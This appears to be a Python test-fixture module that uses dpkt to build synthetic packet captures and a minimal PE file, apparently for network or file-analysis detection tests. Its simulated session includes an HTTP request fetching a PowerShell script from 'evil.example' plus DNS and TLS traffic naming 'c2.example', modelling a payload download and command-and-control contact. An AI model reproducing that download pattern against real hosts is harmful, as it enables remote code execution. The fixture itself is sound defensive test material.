"""Synthetic packet captures and PE files for the B8 tests, made with dpkt's own packet classes and
writers, and a PE header written from the Microsoft PE format description."""
from __future__ import annotations

import io
import socket
import struct

import dpkt

A, B, DNS = "10.0.0.5", "198.51.100.9", "10.0.0.1"


def _ip(src: str, dst: str, segment, proto: int) -> dpkt.ip.IP:
    ip = dpkt.ip.IP(src=socket.inet_aton(src), dst=socket.inet_aton(dst), p=proto, data=segment)
    ip.len = len(ip)
    return ip


def tcp(src: str, sport: int, dst: str, dport: int, flags: int = dpkt.tcp.TH_ACK, data: bytes = b"") -> bytes:
    ip = _ip(src, dst, dpkt.tcp.TCP(sport=sport, dport=dport, flags=flags, data=data), dpkt.ip.IP_PROTO_TCP)
    return bytes(dpkt.ethernet.Ethernet(src=b"\x02" * 6, dst=b"\x04" * 6, type=dpkt.ethernet.ETH_TYPE_IP, data=ip))


def udp(src: str, sport: int, dst: str, dport: int, data: bytes = b"") -> bytes:
    ip = _ip(src, dst, dpkt.udp.UDP(sport=sport, dport=dport, data=data, ulen=8 + len(data)), dpkt.ip.IP_PROTO_UDP)
    return bytes(dpkt.ethernet.Ethernet(src=b"\x02" * 6, dst=b"\x04" * 6, type=dpkt.ethernet.ETH_TYPE_IP, data=ip))


def dns_query(name: str) -> bytes:
    query = dpkt.dns.DNS(id=7, qd=[dpkt.dns.DNS.Q(name=name, type=dpkt.dns.DNS_A, cls=dpkt.dns.DNS_IN)])
    return bytes(query)


def client_hello(sni: str) -> bytes:
    """A TLS 1.2 ClientHello record with one server_name extension (RFC 5246 7.4.1.2, RFC 6066 3)."""
    name = sni.encode("ascii")
    server_name = struct.pack(">HBH", len(name) + 3, 0, len(name)) + name
    extensions = struct.pack(">HH", 0, len(server_name)) + server_name
    body = (b"\x03\x03" + b"\x11" * 32 + b"\x00" + struct.pack(">H", 2) + b"\x13\x01" + b"\x01\x00"
            + struct.pack(">H", len(extensions)) + extensions)
    handshake = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack(">H", len(handshake)) + handshake


def pcap(packets: list[tuple[float, bytes]], ng: bool = False, linktype: int = 1) -> bytes:
    out = io.BytesIO()
    writer = dpkt.pcapng.Writer(out, linktype=linktype) if ng else dpkt.pcap.Writer(out, linktype=linktype)
    for ts, frame in packets:
        writer.writepkt(frame, ts=ts)
    return out.getvalue()


T0 = 1_795_251_601.25


def session() -> list[tuple[float, bytes]]:
    """A TCP connection with an HTTP request, a TLS connection, a DNS query and its answer."""
    return [
        (T0, tcp(A, 49152, B, 80, dpkt.tcp.TH_SYN)),
        (T0 + 0.01, tcp(B, 80, A, 49152, dpkt.tcp.TH_SYN | dpkt.tcp.TH_ACK)),
        (T0 + 0.02, tcp(A, 49152, B, 80, dpkt.tcp.TH_ACK | dpkt.tcp.TH_PUSH,
                        b"GET /a.ps1 HTTP/1.1\r\nHost: evil.example\r\nUser-Agent: curl/8.0\r\n\r\n")),
        (T0 + 0.05, tcp(B, 80, A, 49152, dpkt.tcp.TH_ACK, b"HTTP/1.1 200 OK\r\n\r\nWrite-Host hi")),
        (T0 + 1.0, udp(A, 5353, DNS, 53, dns_query("c2.example"))),
        (T0 + 1.01, udp(DNS, 53, A, 5353, dns_query("c2.example"))),
        (T0 + 2.0, tcp(A, 49153, B, 443, dpkt.tcp.TH_ACK | dpkt.tcp.TH_PUSH, client_hello("c2.example"))),
        (T0 + 2.5, tcp(A, 49152, B, 80, dpkt.tcp.TH_FIN | dpkt.tcp.TH_ACK)),
    ]


def pe(timestamp: int = 1_700_000_000, dll: bool = False) -> bytes:
    """A small PE32 file with one .text section and no directories (Microsoft PE format: MS-DOS stub,
    signature, COFF file header, optional header, section table)."""
    dos = bytearray(64)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 64)
    characteristics = 0x0102 | (0x2000 if dll else 0)
    coff = struct.pack("<HHIIIHH", 0x14C, 1, timestamp, 0, 0, 224, characteristics)
    optional = bytearray(224)
    # magic, linker, sizes, entry point, bases, alignments | versions | win32 version, image and header
    # sizes, checksum | subsystem (3: console), DLL characteristics | stack and heap, loader flags, 16 directories
    struct.pack_into("<HBB" + "I" * 9 + "H" * 6 + "I" * 4 + "HH" + "I" * 6, optional, 0,
                     0x10B, 14, 0, 0x200, 0, 0, 0x1000, 0x1000, 0x2000, 0x400000, 0x1000, 0x200,
                     6, 0, 0, 0, 6, 0, 0, 0x2000, 0x200, 0, 3, 0, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    section = struct.pack("<8sIIIIIIHHI", b".text", 0x10, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
    head = bytes(dos) + b"PE\x00\x00" + coff + bytes(optional) + section
    return head + b"\x00" * (0x200 - len(head)) + b"\xc3" + b"\x00" * 0x1FF
